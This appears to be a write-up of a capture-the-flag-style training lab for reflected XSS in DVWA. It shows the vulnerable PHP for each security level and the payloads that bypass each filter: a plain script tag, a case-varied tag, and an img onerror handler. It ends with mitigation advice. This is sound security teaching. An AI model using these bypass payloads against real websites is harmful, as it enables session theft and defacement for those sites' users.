# DVWA - Reflected XSS

## Description

**Vulnerability:** Reflected Cross-Site Scripting (XSS)
**Impact:** Attacker-controlled input is echoed back into the HTML response unencoded, so a crafted link executes JavaScript in the victim's browser (session theft, keylogging, defacement).

Full vulnerable source for each level is in [`./source/`](./source/).

In these screenshots the injected payload writes a red **`XSS-EXECUTED`** banner into the page to prove the script ran.

---

## LOW Security Level

The `name` parameter is concatenated into the page with no encoding ([`source/low.php`](./source/low.php)):

```php
$html .= '<pre>Hello ' . $_GET[ 'name' ] . '</pre>';
```

A plain `<script>` payload executes:

```
<script>document.body.insertAdjacentHTML('beforeend','<div style=background:#c00;color:#fff>XSS-EXECUTED</div>')</script>
```

(classic proof: `<script>alert(document.cookie)</script>`)

Result:

![Reflected script executes at low level](./screenshots/low.png)

---

## MEDIUM Security Level

A naive blacklist removes the literal string `<script>` — case-sensitive, non-recursive ([`source/medium.php`](./source/medium.php)):

```php
$name = str_replace( '<script>', '', $_GET[ 'name' ] );
```

Trivially bypassed by changing the case, since `str_replace` only matches lowercase `<script>`:

```
<sCRipT>document.body.insertAdjacentHTML('beforeend','<div style=background:#c00;color:#fff>XSS-EXECUTED</div>')</sCRipT>
```

(a nested payload like `<scr<script>ipt>` also defeats the single pass)

Result:

![Case-variation bypass at medium level](./screenshots/medium.png)

---

## HIGH Security Level

A regex strips `script` tags even with characters between the letters ([`source/high.php`](./source/high.php)):

```php
$name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $_GET[ 'name' ] );
```

It only targets `script`, so we avoid that tag entirely and use an event handler on another element:

```
<img src=x onerror="document.body.insertAdjacentHTML('beforeend','<div style=background:#c00;color:#fff>XSS-EXECUTED</div>')">
```

Result:

![img onerror bypass at high level](./screenshots/high.png)

---

## Mitigation

- **Context-aware output encoding** (`htmlspecialchars()` for HTML context) on every piece of reflected data.
- A Content-Security-Policy to block inline script execution as defence-in-depth.
- Never rely on blacklists of tag names — the medium/high levels show they always fall.

## Resources

- https://owasp.org/www-community/attacks/xss/
- https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- https://portswigger.net/web-security/cross-site-scripting/reflected
